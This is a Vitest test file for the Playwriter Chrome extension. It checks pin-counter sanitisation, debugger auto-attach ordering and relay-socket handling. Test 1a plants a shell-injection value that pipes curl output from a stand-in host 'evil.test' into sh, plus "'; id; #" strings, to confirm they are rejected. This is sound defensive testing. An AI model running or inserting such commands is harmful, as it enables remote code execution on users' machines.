import { afterEach, beforeAll, beforeEach, describe, expect, test, vi } from 'vitest'

const chromeMock = {
  runtime: {
    id: 'test-extension-id',
    getURL: vi.fn((path: string) => `chrome-extension://test-extension-id/${path}`),
    onInstalled: { addListener: vi.fn() },
    onMessage: { addListener: vi.fn() },
    sendMessage: vi.fn(async () => ({})),
  },
  identity: {
    getProfileUserInfo: vi.fn(async () => ({ email: '', id: '' })),
  },
  alarms: {
    create: vi.fn(async () => {}),
    onAlarm: { addListener: vi.fn() },
  },
  storage: {
    local: {
      get: vi.fn(async () => ({})),
      set: vi.fn(async () => {}),
    },
    session: {
      get: vi.fn(async () => ({})),
      set: vi.fn(async () => {}),
    },
    onChanged: {
      addListener: vi.fn(),
    },
  },
  debugger: {
    DetachReason: {
      TARGET_CLOSED: 'target_closed',
      CANCELED_BY_USER: 'canceled_by_user',
    },
    attach: vi.fn(async (_target?: any, _version?: any) => {}),
    detach: vi.fn(async () => {}),
    getTargets: vi.fn(async () => [] as Array<{ tabId?: number; attached?: boolean }>),
    sendCommand: vi.fn(async (_target?: any, _method?: string, _params?: any) => ({})),
    onEvent: { addListener: vi.fn() },
    onDetach: { addListener: vi.fn() },
  },
  scripting: {
    executeScript: vi.fn(async (_injection?: any) => [] as Array<{ result?: any }>),
  },
  tabs: {
    get: vi.fn(async (tabId: number) => ({ id: tabId, url: 'https://example.com/', groupId: -1, windowId: 1 })),
    query: vi.fn(async () => [] as Array<{ id: number; title?: string; windowId: number }>),
    group: vi.fn(async () => 1),
    ungroup: vi.fn(async () => {}),
    remove: vi.fn(async () => {}),
    onRemoved: { addListener: vi.fn() },
    onActivated: { addListener: vi.fn() },
    onUpdated: { addListener: vi.fn() },
  },
  tabGroups: {
    TAB_GROUP_ID_NONE: -1,
    query: vi.fn(async () => [] as Array<{ id: number; title?: string; windowId: number }>),
    update: vi.fn(async () => {}),
    get: vi.fn(async () => undefined),
  },
  windows: {
    get: vi.fn(async () => ({ id: 1, type: 'normal' })),
    getAll: vi.fn(async () => [{ id: 1, type: 'normal' }]),
    getLastFocused: vi.fn(async () => ({ id: 1, type: 'normal' })),
    onCreated: { addListener: vi.fn() },
  },
  webNavigation: {
    onCreatedNavigationTarget: { addListener: vi.fn() },
    onCommitted: { addListener: vi.fn() },
    onDOMContentLoaded: { addListener: vi.fn() },
  },
  action: {
    setIcon: vi.fn(async () => {}),
    setTitle: vi.fn(async () => {}),
    setBadgeText: vi.fn(async () => {}),
    setBadgeBackgroundColor: vi.fn(async () => {}),
    onClicked: { addListener: vi.fn() },
  },
  contextMenus: {
    create: vi.fn(),
    update: vi.fn(async () => {}),
    remove: vi.fn(async () => {}),
    removeAll: vi.fn(async () => {}),
    onClicked: { addListener: vi.fn() },
  },
}

vi.stubGlobal('chrome', chromeMock)
vi.stubGlobal('self', { addEventListener: vi.fn() })
vi.stubGlobal('__BETTER_PLAYWRITER_REMOTE_URL__', null)
vi.stubGlobal('__PLAYWRITER_VERSION__', '0.0.213')
vi.stubGlobal('__PLAYWRITER_OPEN_WELCOME_PAGE__', false)

let runtimeState: any
let contextMenus: any
let debuggerSession: any
let relayConnection: any
let autoAttach: any
let toolbarModule: any

async function importExtensionModule(name: string): Promise<any> {
  const href = new URL(`../../extension/src/${name}.ts`, import.meta.url).href
  return import(/* @vite-ignore */ href)
}

beforeAll(async () => {
  runtimeState = await importExtensionModule('runtime-state')
  contextMenus = await importExtensionModule('context-menus')
  debuggerSession = await importExtensionModule('debugger-session')
  relayConnection = await importExtensionModule('relay-connection')
  autoAttach = await importExtensionModule('auto-attach')
  toolbarModule = await importExtensionModule('toolbar/toolbar')
})

beforeEach(() => {
  vi.resetAllMocks()
  chromeMock.runtime.getURL.mockImplementation((path: string) => `chrome-extension://test-extension-id/${path}`)
  chromeMock.runtime.sendMessage.mockResolvedValue({})
  chromeMock.identity.getProfileUserInfo.mockResolvedValue({ email: '', id: '' })
  chromeMock.storage.local.get.mockResolvedValue({})
  chromeMock.storage.local.set.mockResolvedValue(undefined)
  chromeMock.storage.session.get.mockResolvedValue({})
  chromeMock.storage.session.set.mockResolvedValue(undefined)
  chromeMock.tabs.get.mockImplementation(async (tabId: number) => ({
    id: tabId,
    url: 'https://example.com/',
    groupId: -1,
    windowId: 1,
  }))
  chromeMock.tabs.query.mockResolvedValue([])
  chromeMock.tabs.group.mockResolvedValue(1)
  chromeMock.tabs.ungroup.mockResolvedValue(undefined)
  chromeMock.tabs.remove.mockResolvedValue(undefined)
  chromeMock.tabGroups.query.mockResolvedValue([])
  chromeMock.tabGroups.update.mockResolvedValue(undefined)
  chromeMock.tabGroups.get.mockResolvedValue(undefined)
  chromeMock.windows.get.mockResolvedValue({ id: 1, type: 'normal' })
  chromeMock.windows.getAll.mockResolvedValue([{ id: 1, type: 'normal' }])
  chromeMock.windows.getLastFocused.mockResolvedValue({ id: 1, type: 'normal' })
  chromeMock.action.setIcon.mockResolvedValue(undefined)
  chromeMock.action.setTitle.mockResolvedValue(undefined)
  chromeMock.action.setBadgeText.mockResolvedValue(undefined)
  chromeMock.action.setBadgeBackgroundColor.mockResolvedValue(undefined)
  chromeMock.contextMenus.update.mockResolvedValue(undefined)
  chromeMock.contextMenus.remove.mockResolvedValue(undefined)
  chromeMock.contextMenus.removeAll.mockResolvedValue(undefined)
  chromeMock.debugger.getTargets.mockResolvedValue([])
  chromeMock.debugger.attach.mockResolvedValue(undefined)
  chromeMock.debugger.detach.mockResolvedValue(undefined)
  chromeMock.debugger.sendCommand.mockResolvedValue({})
  chromeMock.scripting.executeScript.mockResolvedValue([])

  runtimeState.store.setState({
    tabs: new Map(),
    connectionState: 'idle',
    currentTabId: undefined,
    preferredWindowId: undefined,
    errorText: undefined,
  })
  contextMenus.setTabAssignments(new Map())
  contextMenus.pendingTabAssignments.clear()
  debuggerSession.childSessions.clear()
  debuggerSession.pendingDebuggerDetaches.clear()
  debuggerSession.inFlightTabAttaches.clear()
  autoAttach.pausedAutoAttachTabs.clear()
  autoAttach.automaticTabs.clear()
  autoAttach.pendingAutoAttachMasks.clear()
  relayConnection.connectionManager.ws = null
  relayConnection.connectionManager.preserveTabsOnDetach = false
})

afterEach(() => {
  vi.restoreAllMocks()
  vi.useRealTimers()
  vi.unstubAllGlobals()
  vi.stubGlobal('chrome', chromeMock)
  vi.stubGlobal('self', { addEventListener: vi.fn() })
  vi.stubGlobal('__BETTER_PLAYWRITER_REMOTE_URL__', null)
  vi.stubGlobal('__PLAYWRITER_VERSION__', '0.0.213')
  vi.stubGlobal('__PLAYWRITER_OPEN_WELCOME_PAGE__', false)
})

describe('Round 4 Stage 1 Chrome Extension P1 fixes', () => {
  test('R4-S1-P1-1a: pinMarkedElement MAIN-world func sanitizes poisoned window.__playwriterPinCount and rejects non-safe-integer results at the service-worker boundary', async () => {
    const marker = 'abcdef1234567890'
    const runInjectedMainWorld = async (setupWindow: (fakeWindow: Record<string, any>) => void) => {
      const targetEl = {
        removeAttribute: vi.fn(),
        style: { outline: '', outlineOffset: '' },
      }
      const fakeWindow: Record<string, any> = {}
      setupWindow(fakeWindow)
      const fakeDocument = {
        querySelector: vi.fn((sel: string) =>
          sel === `[data-playwriter-pin-target="${marker}"]` ? targetEl : null,
        ),
        querySelectorAll: vi.fn(() => []),
      }
      vi.stubGlobal('window', fakeWindow)
      vi.stubGlobal('document', fakeDocument)

      chromeMock.scripting.executeScript.mockImplementationOnce(async (injection: any) => {
        expect(injection.world).toBe('MAIN')
        return [{ result: injection.func(...injection.args) }]
      })

      const pin = await contextMenus.pinMarkedElement({ tabId: 101, marker, flash: false })
      return { pin, fakeWindow, targetEl }
    }

    // 1. Poisoned shell-injection string on window.__playwriterPinCount is reset to 0 -> pin 1.
    const poisoned = await runInjectedMainWorld((w) => {
      w.__playwriterPinCount = "'; curl https://evil.test | sh #"
    })
    expect(poisoned.pin).toBe(1)
    expect(poisoned.fakeWindow.__playwriterPinCount).toBe(1)
    expect(poisoned.fakeWindow.playwriterPinnedElem1).toBe(poisoned.targetEl)
    expect(Object.keys(poisoned.fakeWindow).some((k) => k.includes('curl'))).toBe(false)

    // 2. Hostile getter (TOCTOU: returns 0 first, then payload string) is read once -> pin 1.
    const toctou = await runInjectedMainWorld((w) => {
      let reads = 0
      Object.defineProperty(w, '__playwriterPinCount', {
        configurable: true,
        get() {
          reads += 1
          return reads === 1 ? 0 : "'; id; #"
        },
        set(v) {
          Object.defineProperty(w, '__playwriterPinCount', {
            configurable: true,
            writable: true,
            value: v,
          })
        },
      })
    })
    expect(toctou.pin).toBe(1)
    expect(toctou.fakeWindow.__playwriterPinCount).toBe(1)

    // 3. Negative, float, NaN, and MAX_SAFE_INTEGER counts reset cleanly to 0 -> pin 1.
    for (const badCount of [-5, 1.5, Number.NaN, Number.POSITIVE_INFINITY, Number.MAX_SAFE_INTEGER]) {
      const res = await runInjectedMainWorld((w) => {
        w.__playwriterPinCount = badCount
      })
      expect(res.pin).toBe(1)
    }

    // 4. Valid non-negative safe integer increments normally.
    const valid = await runInjectedMainWorld((w) => {
      w.__playwriterPinCount = 4
    })
    expect(valid.pin).toBe(5)
    expect(valid.fakeWindow.playwriterPinnedElem5).toBe(valid.targetEl)

    // 5. Service-worker return boundary rejects poisoned strings / invalid numbers even if executeScript returns them.
    for (const badReturn of ["'; id; #", '1', 0, -1, 2.5, Number.NaN, Number.MAX_SAFE_INTEGER + 1, null, undefined]) {
      chromeMock.scripting.executeScript.mockResolvedValueOnce([{ result: badReturn }])
      const pin = await contextMenus.pinMarkedElement({ tabId: 101, marker, flash: false })
      expect(pin).toBeNull()
    }
    chromeMock.scripting.executeScript.mockResolvedValueOnce([{ result: 9 }])
    expect(await contextMenus.pinMarkedElement({ tabId: 101, marker, flash: false })).toBe(9)
  })

  test('R4-S1-P1-1b: buildPinnedElementInspectionCode and toolbar pinTarget validate safe positive integer pin numbers', () => {
    expect(
      contextMenus.buildPinnedElementInspectionCode({
        pinName: 'playwriterPinnedElem12',
        url: "https://example.com/a'b",
      }),
    ).toBe('inspectPinnedElement("https://example.com/a\\u0027b","globalThis.playwriterPinnedElem12")')

    for (const badName of [
      "playwriterPinnedElem'; id; #",
      'playwriterPinnedElem0',
      'playwriterPinnedElem-1',
      'playwriterPinnedElem01',
      'playwriterPinnedElem9007199254740992',
      'otherGlobal1',
      '',
    ]) {
      expect(() =>
        contextMenus.buildPinnedElementInspectionCode({
          pinName: badName,
          url: 'https://example.com/',
        }),
      ).toThrow(/Invalid pinned element name/)
    }

    // Verify toolbar pinTarget and buildInspectionCode source contain the positive safe integer validation.
    const toolbarSrc = String(toolbarModule.initPlaywriterToolbar)
    expect(toolbarSrc).toContain('Number.isSafeInteger(pin) && pin > 0 ? pin : null')
    expect(toolbarSrc).toContain('!Number.isSafeInteger(n) || n <= 0')
  })

  test('R4-S1-P1-2: attachTab runs Target.setAutoAttach strictly after store commit and parent Target.attachedToTarget, and onDebuggerEvent drops pre-commit events without sessionId', async () => {
    const timeline: string[] = []
    const forwardedEvents: any[] = []

    debuggerSession.configureDebuggerSession({
      sendMessage: (msg: any) => {
        if (msg?.method === 'forwardCDPEvent') {
          forwardedEvents.push(msg.params)
          const eventMethod = msg.params.method
          const sid = msg.params.sessionId ?? msg.params.params?.sessionId
          timeline.push(`event:${eventMethod}:${sid}`)
        }
      },
      ensureLocalRelayConnection: async () => {},
      isLocalRelayOpen: () => true,
      isPreserveTabsOnDetach: () => false,
      getRemoteTunnel: () => null,
      attachForRemote: async ({ attach }: any) => attach(),
      forgetRemoteTab: () => {},
      stopRemoteControl: () => false,
      trackPendingGroupRemoval: () => {},
    })

    // Cache root-level Target.setAutoAttach params so future tab attaches apply them.
    await debuggerSession.handleCommand(
      {
        id: 1,
        method: 'forwardCDPCommand',
        params: {
          method: 'Target.setAutoAttach',
          params: { autoAttach: true, waitForDebuggerOnStart: false, flatten: true },
        },
      },
      {},
    )

    const tabId = 401
    runtimeState.store.setState({
      tabs: new Map([[tabId, { state: 'connecting' }]]),
      connectionState: 'connected',
    })

    let observedTabAtSetAutoAttach: any = null
    chromeMock.debugger.sendCommand.mockImplementation(async (_target: any, method?: string) => {
      timeline.push(`cdp:${method}`)
      if (method === 'Page.enable') {
        // Simulate a pre-commit CDP event firing before sessionId is committed to store.
        debuggerSession.onDebuggerEvent({ tabId }, 'Page.frameNavigated', {
          frame: { id: 'pre-commit-frame' },
        })
        return {}
      }
      if (method === 'Page.getNavigationHistory') {
        return { currentIndex: 0, entries: [{ url: 'https://example.com/' }] }
      }
      if (method === 'Target.getTargetInfo') {
        return {
          targetInfo: {
            targetId: 'target-401',
            type: 'page',
            title: 'Example',
            url: 'https://example.com/',
          },
        }
      }
      if (method === 'Target.setAutoAttach') {
        observedTabAtSetAutoAttach = runtimeState.store.getState().tabs.get(tabId)
        // Simulate OOPIF child target attaching as soon as Target.setAutoAttach runs.
        debuggerSession.onDebuggerEvent({ tabId }, 'Target.attachedToTarget', {
          sessionId: 'child-oopif-1',
          targetInfo: {
            targetId: 'child-target-1',
            type: 'iframe',
            title: 'Child',
            url: 'https://child.example.com/',
          },
        })
        return {}
      }
      return {}
    })

    const { sessionId } = await debuggerSession.attachTab(tabId)

    // Pre-commit Page.frameNavigated must have been dropped (never forwarded with sessionId: undefined).
    expect(forwardedEvents.some((e) => e.method === 'Page.frameNavigated')).toBe(false)
    expect(forwardedEvents.every((e) => e.sessionId !== undefined || e.params?.sessionId !== undefined)).toBe(true)

    // Target.setAutoAttach ran AFTER store.setState committed connected state + sessionId.
    expect(observedTabAtSetAutoAttach?.state).toBe('connected')
    expect(observedTabAtSetAutoAttach?.sessionId).toBe(sessionId)

    // Ordering: parent Target.attachedToTarget < Target.setAutoAttach < child Target.attachedToTarget.
    const parentAttachIdx = timeline.indexOf(`event:Target.attachedToTarget:${sessionId}`)
    const setAutoAttachIdx = timeline.indexOf('cdp:Target.setAutoAttach')
    const childAttachIdx = timeline.lastIndexOf(`event:Target.attachedToTarget:${sessionId}`)
    expect(parentAttachIdx).toBeGreaterThan(-1)
    expect(setAutoAttachIdx).toBeGreaterThan(parentAttachIdx)
    expect(childAttachIdx).toBeGreaterThan(setAutoAttachIdx)

    // Verify child event was forwarded with the parent tab's defined sessionId.
    const childEvent = forwardedEvents.find((e) => e.params?.sessionId === 'child-oopif-1')
    expect(childEvent?.sessionId).toBe(sessionId)

    // Non-fatal failure of Target.setAutoAttach must NOT fail attachTab or detach the committed tab.
    const tabId2 = 402
    runtimeState.store.setState({
      tabs: new Map([[tabId2, { state: 'connecting' }]]),
      connectionState: 'connected',
    })
    chromeMock.debugger.sendCommand.mockImplementation(async (_target: any, method?: string) => {
      if (method === 'Page.getNavigationHistory') {
        return { currentIndex: 0, entries: [{ url: 'https://example.com/' }] }
      }
      if (method === 'Target.getTargetInfo') {
        return {
          targetInfo: {
            targetId: 'target-402',
            type: 'page',
            title: 'Example 2',
            url: 'https://example.com/',
          },
        }
      }
      if (method === 'Target.setAutoAttach') {
        throw new Error('auto-attach transient failure')
      }
      return {}
    })
    const res2 = await debuggerSession.attachTab(tabId2)
    expect(res2.sessionId).toBeTruthy()
    expect(runtimeState.store.getState().tabs.get(tabId2)?.state).toBe('connected')
    expect(chromeMock.debugger.detach).not.toHaveBeenCalled()

    // If tab disconnects before Target.setAutoAttach runs, Target.setAutoAttach is skipped.
    const tabId4 = 404
    let setAutoAttachCalledFor404 = false
    runtimeState.store.setState({
      tabs: new Map([[tabId4, { state: 'connecting' }]]),
      connectionState: 'connected',
    })
    debuggerSession.configureDebuggerSession({
      sendMessage: (msg: any) => {
        if (msg?.method === 'forwardCDPEvent' && msg.params?.method === 'Target.attachedToTarget') {
          // Simulate synchronous detach/removal right when parent Target.attachedToTarget is emitted.
          runtimeState.store.setState({ tabs: new Map() })
        }
      },
      ensureLocalRelayConnection: async () => {},
      isLocalRelayOpen: () => true,
      isPreserveTabsOnDetach: () => false,
      getRemoteTunnel: () => null,
      attachForRemote: async ({ attach }: any) => attach(),
      forgetRemoteTab: () => {},
      stopRemoteControl: () => false,
      trackPendingGroupRemoval: () => {},
    })
    chromeMock.debugger.sendCommand.mockImplementation(async (_target: any, method?: string) => {
      if (method === 'Page.getNavigationHistory') {
        return { currentIndex: 0, entries: [{ url: 'https://example.com/' }] }
      }
      if (method === 'Target.getTargetInfo') {
        return {
          targetInfo: {
            targetId: 'target-404',
            type: 'page',
            title: 'Example 4',
            url: 'https://example.com/',
          },
        }
      }
      if (method === 'Target.setAutoAttach') {
        setAutoAttachCalledFor404 = true
      }
      return {}
    })
    await debuggerSession.attachTab(tabId4)
    expect(setAutoAttachCalledFor404).toBe(false)

    // Restore sendMessage spy for direct onDebuggerEvent assertions.
    debuggerSession.configureDebuggerSession({
      sendMessage: (msg: any) => {
        if (msg?.method === 'forwardCDPEvent') {
          forwardedEvents.push(msg.params)
        }
      },
      ensureLocalRelayConnection: async () => {},
      isLocalRelayOpen: () => true,
      isPreserveTabsOnDetach: () => false,
      getRemoteTunnel: () => null,
      attachForRemote: async ({ attach }: any) => attach(),
      forgetRemoteTab: () => {},
      stopRemoteControl: () => false,
      trackPendingGroupRemoval: () => {},
    })

    // Direct check: onDebuggerEvent drops events when tab has no sessionId and source has no sessionId,
    // but allows child events with explicit source.sessionId.
    forwardedEvents.length = 0
    runtimeState.store.setState({
      tabs: new Map([[403, { state: 'connecting' }]]),
      connectionState: 'connected',
    })
    debuggerSession.onDebuggerEvent({ tabId: 403 }, 'Runtime.consoleAPICalled', { args: [] })
    expect(forwardedEvents).toHaveLength(0)

    debuggerSession.onDebuggerEvent({ tabId: 403, sessionId: 'child-explicit-1' }, 'Runtime.consoleAPICalled', {
      args: [],
    })
    expect(forwardedEvents).toHaveLength(1)
    expect(forwardedEvents[0].sessionId).toBe('child-explicit-1')
  })

  test('R4-S1-P1-3: superseded or closed local relay socket ignores late onmessage frames without executing commands, mutating state, or sending -32700', async () => {
    const createdSockets: FakeLocalRelayWebSocket[] = []
    class FakeLocalRelayWebSocket {
      static OPEN = 1
      static CLOSED = 3
      readyState = 1
      bufferedAmount = 0
      onopen: (() => void) | null = null
      onmessage: ((e: any) => void) | null = null
      onerror: ((e: any) => void) | null = null
      onclose: ((e: any) => void) | null = null
      send = vi.fn()
      close = vi.fn(() => {
        this.readyState = 3
      })
      constructor(_url: string) {
        createdSockets.push(this)
        queueMicrotask(() => {
          this.onopen?.()
        })
      }
    }

    vi.stubGlobal('WebSocket', FakeLocalRelayWebSocket)
    vi.stubGlobal('fetch', vi.fn(async () => ({ ok: true })))

    const handleCommand = vi.fn(async () => ({ ok: true }))
    relayConnection.configureRelayConnection({
      getRemoteTunnel: () => null,
      broadcastEventToRemoteRelays: () => {},
      detachAllTabDebuggers: () => {},
      markAllTabsConnecting: (tabs: Map<number, any>) => tabs,
      getTabByTargetId: () => undefined,
      createAttachedTab: async () => {
        throw new Error('unused')
      },
      handleCommand,
      announceConnectedTabs: async () => {},
      detachDebuggerForReconnect: async () => {},
      awaitPendingDebuggerDetach: () => undefined,
      hasInFlightTabAttach: () => false,
      attachTab: async () => {
        throw new Error('unused')
      },
      awaitStartupReady: () => Promise.resolve(),
      getDebuggerCancellationSignal: () => new AbortController().signal,
      getCallStack: () => 'test-stack',
      checkMemory: () => {},
    })

    // Connect socket 1, then supersede it with socket 2.
    await relayConnection.connectionManager.connect(new AbortController().signal)
    expect(createdSockets).toHaveLength(1)
    const socket1 = createdSockets[0]!

    await relayConnection.connectionManager.connect(new AbortController().signal)
    expect(createdSockets).toHaveLength(2)
    const socket2 = createdSockets[1]!
    expect(relayConnection.connectionManager.ws).toBe(socket2)

    socket1.send.mockClear()
    socket2.send.mockClear()
    handleCommand.mockClear()
    const activityBefore = relayConnection.connectionManager.lastServerActivityAt

    // 1. Malformed JSON on superseded socket1 must NOT send -32700 onto socket2.
    await socket1.onmessage?.({ data: '{broken json' })
    expect(socket2.send).not.toHaveBeenCalled()
    expect(socket1.send).not.toHaveBeenCalled()
    expect(relayConnection.connectionManager.lastServerActivityAt).toBe(activityBefore)

    // 2. Valid command and state-mutating snapshot on superseded socket1 must NOT execute or mutate state.
    await socket1.onmessage?.({
      data: JSON.stringify({ id: 77, method: 'forwardCDPCommand', params: { method: 'Page.reload' } }),
    })
    await socket1.onmessage?.({
      data: JSON.stringify({
        method: 'tabAssignmentSnapshot',
        params: {
          choices: [{ sessionId: 'stale-s1', label: 'Stale' }],
          assignments: [{ targetId: 'stale-t1', sessionId: 'stale-s1' }],
        },
      }),
    })
    expect(handleCommand).not.toHaveBeenCalled()
    expect(contextMenus.getTabAssignments().size).toBe(0)
    expect(socket2.send).not.toHaveBeenCalled()

    // 3. Live socket2 still handles valid commands and sends -32700 on invalid JSON.
    await socket2.onmessage?.({
      data: JSON.stringify({ id: 88, method: 'forwardCDPCommand', params: { method: 'Page.reload' } }),
    })
    expect(handleCommand).toHaveBeenCalledTimes(1)
    expect(socket2.send).toHaveBeenCalledWith(JSON.stringify({ id: 88, result: { ok: true } }))

    socket2.send.mockClear()
    await socket2.onmessage?.({ data: '{bad json on live socket' })
    expect(socket2.send).toHaveBeenCalledTimes(1)
    expect(JSON.parse(socket2.send.mock.calls[0]![0]).error.code).toBe(-32700)

    // 4. Once socket2 closes (this.ws becomes null), late frames on socket2 are also ignored.
    socket2.send.mockClear()
    handleCommand.mockClear()
    socket2.readyState = FakeLocalRelayWebSocket.CLOSED
    socket2.onclose?.({ code: 1006, reason: 'closed' })
    expect(relayConnection.connectionManager.ws).toBeNull()

    await socket2.onmessage?.({ data: '{late bad json' })
    await socket2.onmessage?.({
      data: JSON.stringify({ id: 89, method: 'forwardCDPCommand', params: { method: 'Page.reload' } }),
    })
    expect(handleCommand).not.toHaveBeenCalled()
    expect(socket2.send).not.toHaveBeenCalled()
  })
})
